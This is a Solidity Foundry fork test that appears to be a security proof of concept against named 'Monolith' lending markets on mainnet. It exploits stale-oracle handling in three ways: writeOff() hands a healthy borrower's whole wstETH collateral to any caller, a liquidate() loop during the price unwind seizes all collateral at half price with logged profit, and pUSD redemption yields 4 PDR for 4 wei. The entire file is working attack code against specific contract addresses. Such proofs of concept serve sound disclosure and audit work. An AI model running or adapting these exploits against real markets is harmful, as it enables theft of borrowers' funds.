// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.24;

import "forge-std/Test.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}

interface IFeedLike {
    function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80);
}

interface ILenderLike {
    function adjust(address account, int256 collateralDelta, int256 debtDelta) external;
    function setRedemptionStatus(address account, bool chooseRedeemable) external;
    function writeOff(address borrower, address to) external returns (bool);
    function liquidate(address borrower, uint256 repayAmount, uint256 minCollateralOut) external returns (uint256);
    function redeem(address borrower, uint256 amountIn, uint256 minAmountOut) external returns (uint256);
    function getCollateralPrice() external view returns (uint256 price, bool reduceOnly, bool allowLiquidations);
    function getDebtOf(address account) external view returns (uint256);
    function collateralBalances(address account) external view returns (uint256);
    function coin() external view returns (address);
    function collateral() external view returns (address);
    function feed() external view returns (address);
    function stalenessThreshold() external view returns (uint256);
    function collateralFactor() external view returns (uint256);
    function minDebt() external view returns (uint256);
    function isRedeemable(address) external view returns (bool);
}

/// @title Monolith stale-oracle collateral seizure PoC
/// @notice Fork test pinned to mainnet block 26731663 (2026-12-28). Reproduces:
///  1. writeOff() after stalenessThreshold + 24 h hands a healthy borrower's collateral to anyone
///  2. liquidate() loop 12 h into the price unwind seizes all collateral at half price
///  3. pUSD market: static feed + 365 d threshold makes collateral redeemable for a few wei
/// Run: forge test --fork-url $ETH_RPC --fork-block-number 26731663 -vvv
contract MonolithStalenessPoC is Test {
    // SwanUSD / wstETH market
    ILenderLike constant SWAN = ILenderLike(0x4ed5c72816abc1b67ac31ddabe31cff4a8c56a15);
    IERC20Like constant WSTETH = IERC20Like(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0);

    // pUSD / PDR market #2 (static $10 feed, 8,760 h staleness threshold, not reduce-only)
    ILenderLike constant PUSD = ILenderLike(0x7360f85b7c8da547ef1c0a01601dadf9b81ed132);
    IERC20Like constant PDR = IERC20Like(0xd2047c3d625ac35226973c0aa6e5c36f4bb10b85);

    address victim = address(0xBEEF01);
    address attacker = address(0xBEEF02);

    function _open(ILenderLike l, IERC20Like coll, address who, uint256 collAmt, uint256 debtAmt) internal {
        deal(address(coll), who, collAmt);
        vm.startPrank(who);
        coll.approve(address(l), type(uint256).max);
        l.adjust(who, int256(collAmt), int256(debtAmt));
        vm.stopPrank();
    }

    /// @notice Stale oracle longer than threshold + 24 h -> price sentinel 1 -> writeOff() gives a
    ///         healthy borrower's entire collateral to any caller, for zero Coin.
    function test_swanUSD_writeOff_after_staleness() public {
        uint256 th = SWAN.stalenessThreshold();
        assertEq(th, 30 hours, "SwanUSD staleness threshold");

        _open(SWAN, WSTETH, victim, 10e18, 10_000e18); // 10 wstETH -> 10,000 SwanUSD

        (uint256 p0, bool ro0, bool al0) = SWAN.getCollateralPrice();
        assertFalse(ro0, "fresh price is not reduce-only");
        assertTrue(al0);
        uint256 power0 = p0 * 10e18 * SWAN.collateralFactor() / 1e18 / 10_000;
        assertGe(power0, SWAN.getDebtOf(victim), "victim starts healthy");
        uint256 collBefore = SWAN.collateralBalances(victim);
        assertEq(collBefore, 10e18);

        vm.warp(block.timestamp + th + 24 hours + 1);

        (uint256 p1, bool ro1, bool al1) = SWAN.getCollateralPrice();
        assertEq(p1, 1, "sentinel price = 1");
        assertTrue(ro1, "reduce-only");
        assertTrue(al1, "liquidations / redeem / writeOff still enabled");

        vm.prank(attacker);
        SWAN.writeOff(victim, attacker);

        assertEq(SWAN.collateralBalances(victim), 0, "victim collateral wiped");
        assertEq(WSTETH.balanceOf(attacker), collBefore, "attacker received all collateral for ~0");
        assertEq(SWAN.getDebtOf(victim), 0, "victim debt socialised to other borrowers");

        emit log_named_uint("collateralValue used by writeOff (wei-USD)", p1 * collBefore / 1e18);
        emit log_named_uint("wstETH seized by attacker (wei)", WSTETH.balanceOf(attacker));
    }

    /// @notice 12 h into the 24 h unwind (price halved) repeated liquidate() calls repay ~46 % of
    ///         face value and seize 100 % of the collateral.
    function test_swanUSD_liquidate_during_unwind() public {
        _open(SWAN, WSTETH, victim, 10e18, 10_000e18);

        (, int256 trueAnswer,, uint256 updatedAt,) = IFeedLike(SWAN.feed()).latestRoundData();
        uint256 truePrice = uint256(trueAnswer); // 18-dec USD per wstETH

        vm.warp(updatedAt + SWAN.stalenessThreshold() + 12 hours); // price factor 0.5
        (uint256 p,, bool al) = SWAN.getCollateralPrice();
        assertTrue(al);
        assertApproxEqRel(p, truePrice / 2, 1e15, "price halved by the unwind");

        IERC20Like coin = IERC20Like(SWAN.coin());
        deal(address(coin), attacker, 50_000e18);

        vm.startPrank(attacker);
        coin.approve(address(SWAN), type(uint256).max);
        uint256 coinBefore = coin.balanceOf(attacker);
        for (uint256 i = 0; i < 12; i++) {
            try SWAN.liquidate(victim, type(uint256).max, 0) returns (uint256) {} catch {
                break;
            }
        }
        uint256 spent = coinBefore - coin.balanceOf(attacker);
        vm.stopPrank();

        uint256 seized = WSTETH.balanceOf(attacker);
        uint256 trueValue = seized * truePrice / 1e18;

        emit log_named_uint("wstETH seized (wei)", seized);
        emit log_named_uint("SwanUSD spent (1e18)", spent);
        emit log_named_uint("true USD value seized (1e18)", trueValue);
        emit log_named_uint("profit (1e18 USD)", trueValue > spent ? trueValue - spent : 0);

        assertEq(seized, 10e18, "all collateral seized");
        assertEq(SWAN.collateralBalances(victim), 0, "victim collateral zero");
        assertEq(SWAN.getDebtOf(victim), 0, "leftover debt written off");
        assertGt(trueValue, spent * 2, "collateral worth more than 2x the Coin spent");
    }

    /// @notice pUSD market #2 uses a static feed (updatedAt written once) with a 365-day threshold:
    ///         from ~2027-11-10 the sentinel price makes a redeemable position's PDR cost 4 wei.
    function test_pusd_static_feed_expires() public {
        assertEq(PUSD.stalenessThreshold(), 8760 hours, "pUSD staleness threshold");
        assertEq(PUSD.collateralFactor(), 8500, "pUSD CF");
        assertEq(PUSD.minDebt(), 1e15, "pUSD minDebt");

        (, int256 answer,, uint256 updatedAt,) = IFeedLike(PUSD.feed()).latestRoundData();
        assertEq(uint256(answer), 10e18, "static $10 feed");
        assertEq(updatedAt, 1794227466, "updatedAt written once at deployment");

        // redeemable (free-debt) position: 10 PDR collateral, 50 pUSD debt
        deal(address(PDR), victim, 10e18);
        vm.startPrank(victim);
        PDR.approve(address(PUSD), type(uint256).max);
        PUSD.setRedemptionStatus(victim, true);
        PUSD.adjust(victim, int256(10e18), int256(50e18));
        vm.stopPrank();
        assertTrue(PUSD.isRedeemable(victim), "victim opted into free debt");
        assertEq(PUSD.getDebtOf(victim), 50e18, "victim debt");

        // warp past updatedAt + threshold + 24 h unwind
        vm.warp(updatedAt + 8760 hours + 24 hours + 1);

        (uint256 price, bool ro, bool al) = PUSD.getCollateralPrice();
        assertEq(price, 1, "sentinel price");
        assertTrue(ro);
        assertTrue(al, "redeem still enabled");

        IERC20Like coin = IERC20Like(PUSD.coin());
        deal(address(coin), attacker, 1e18);

        vm.startPrank(attacker);
        coin.approve(address(PUSD), type(uint256).max);
        uint256 out = PUSD.redeem(victim, 4, 0); // 4 wei of pUSD
        vm.stopPrank();

        emit log_named_uint("pUSD paid (wei)", 4);
        emit log_named_uint("PDR received (wei)", out);

        assertEq(out, 4e18, "4 wei of pUSD buys 4 PDR (oracle says $40)");
        assertEq(PDR.balanceOf(attacker), out);
        assertEq(PUSD.collateralBalances(victim), 10e18 - out);
    }
}
